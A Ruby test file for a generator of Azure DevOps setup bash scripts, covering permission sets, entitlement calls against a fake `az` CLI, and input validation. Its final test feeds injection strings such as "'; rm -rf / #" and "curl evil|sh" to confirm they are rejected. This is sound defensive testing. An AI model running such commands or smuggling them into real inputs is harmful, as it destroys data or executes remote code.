# frozen_string_literal: true

require "test_helper"

module AzureDevops
  class SetupScriptTest < ActiveSupport::TestCase
    TENANT = "0d421812-dc08-4360-ae7c-49f1c4403165"
    CLIENT = "32f420a7-0c91-4a35-bfe8-80ad4869b837"

    def script(**overrides)
      SetupScript.new(organization: "contoso", tenant_id: TENANT, client_id: CLIENT, **overrides).to_s
    end

    def assert_valid_bash(text)
      Tempfile.create([ "setup", ".sh" ]) do |file|
        file.write(text)
        file.flush
        _out, err, status = Open3.capture3("bash", "-n", file.path)
        assert_predicate status, :success?, err
      end
    end

    test "both permission sets are well-formed shell" do
      assert_valid_bash(script(flavor: "contributors"))
      assert_valid_bash(script(flavor: "custom"))
    end

    test "Contributors adds the app with a Basic license and the project Contributors group" do
      text = script

      assert_includes text, "accountLicenseType"
      assert_includes text, "express"
      assert_includes text, "projectContributor"
      assert_not_includes text, "repoV2"
    end

    test "the custom set grants only what Aixle needs, on the identity rather than a group" do
      text = script(flavor: "custom")

      %w[GenericRead GenericContribute CreateBranch PullRequestContribute WORK_ITEM_READ WORK_ITEM_WRITE ViewBuilds].each do |action|
        assert_includes text, action
      end
      assert_not_includes text, "projectContributor"
      assert_not_includes text, "ForcePush"
      assert_not_includes text, "PolicyExempt"
      assert_not_includes text, "PullRequestBypassPolicy"
    end

    test "Service Hooks can be left out" do
      assert_includes script(service_hooks: true), "SERVICE_HOOKS=1"
      assert_includes script(service_hooks: false), "SERVICE_HOOKS=0"
    end

    test "names the organization and the app, and takes project names as arguments" do
      text = script

      assert_includes text, "ORG='contoso'"
      assert_includes text, "CLIENT_ID='#{CLIENT}'"
      assert_includes text, %(Usage: $0 <Azure DevOps project name>...)
    end

    # The script runs against a stand-in `az` that logs each call and answers the
    # entitlement POST the way Azure does: nothing for an app it has just added, and the
    # app's member id for one that is already in the organization.
    FAKE_AZ = <<~'BASH'
      #!/usr/bin/env bash
      echo "$*" >> "$AZ_LOG"
      case "$*" in
        "ad sp show"*) echo 9550df62-80e0-4551-821e-ba38e4a7e876 ;;
        *"--method post"*serviceprincipalentitlements*) echo "$ALREADY_MEMBER" ;;
        *"--method patch"*) echo "$PATCH_REFUSED" ;;
        *_apis/projects*) echo 3f1c2b9e-0b5a-4f7e-9a51-6f3d2c1b0a99 ;;
        *securitynamespaces*) echo 4 ;;
      esac
    BASH

    def run_script(text, already_member: "", patch_refused: "")
      Dir.mktmpdir do |dir|
        File.write(File.join(dir, "az"), FAKE_AZ)
        File.chmod(0o755, File.join(dir, "az"))
        File.write(File.join(dir, "setup.sh"), text)
        log = File.join(dir, "az.log")
        env = { "PATH" => "#{dir}:#{ENV.fetch('PATH')}", "AZ_LOG" => log, "ALREADY_MEMBER" => already_member,
                "PATCH_REFUSED" => patch_refused }
        _out, err, status = Open3.capture3(env, "bash", File.join(dir, "setup.sh"), "Customer Platform")
        [ status, err, File.exist?(log) ? File.readlines(log, chomp: true) : [] ]
      end
    end

    test "a first run adds the app with its project memberships in one request" do
      status, err, calls = run_script(script)

      assert_predicate status, :success?, err
      assert_equal 1, calls.count { |call| call.include?("serviceprincipalentitlements") }
      assert_includes calls.find { |call| call.include?("serviceprincipalentitlements") }, "projectContributor"
    end

    # Azure applies no project memberships to an app that is already in the organization.
    test "running it again for another project adds the membership to the app's existing entitlement" do
      member = "5b5a9f43-6f42-4b8e-9d0e-3c3f6a7d2e10"

      status, err, calls = run_script(script, already_member: member)

      assert_predicate status, :success?, err
      patch = calls.find { |call| call.include?("--method patch") }
      assert_includes patch, "serviceprincipalentitlements/#{member}"
      assert_includes patch, "/projectEntitlements/3f1c2b9e-0b5a-4f7e-9a51-6f3d2c1b0a99"
      assert_includes patch, "projectContributor"
      assert_empty err
    end

    test "says what to do by hand when Azure will not add the memberships" do
      status, err, = run_script(script, already_member: "5b5a9f43-6f42-4b8e-9d0e-3c3f6a7d2e10",
                                        patch_refused: "refused")
      assert_predicate status, :success?
      assert_match(/Contributors group\s+by hand/, err)

      _status, err, calls = run_script(script, already_member: "00000000-0000-0000-0000-000000000000")
      assert(calls.none? { |call| call.include?("--method patch") })
      assert_match(/by hand/, err)
    end

    test "the custom set never patches project memberships" do
      status, err, calls = run_script(script(flavor: "custom"), already_member: "5b5a9f43-6f42-4b8e-9d0e-3c3f6a7d2e10")

      assert_predicate status, :success?, err
      assert(calls.none? { |call| call.include?("--method patch") })
    end

    test "refuses anything that is not the expected shape, so nothing can be injected" do
      assert_raises(ValidationFailed) { script(client_id: "'; rm -rf / #") }
      assert_raises(ValidationFailed) { script(tenant_id: "$(whoami)") }
      assert_raises(ValidationFailed) { SetupScript.new(organization: "x; curl evil|sh", tenant_id: TENANT, client_id: CLIENT) }
      assert_raises(ValidationFailed) { script(flavor: "admin") }
    end
  end
end
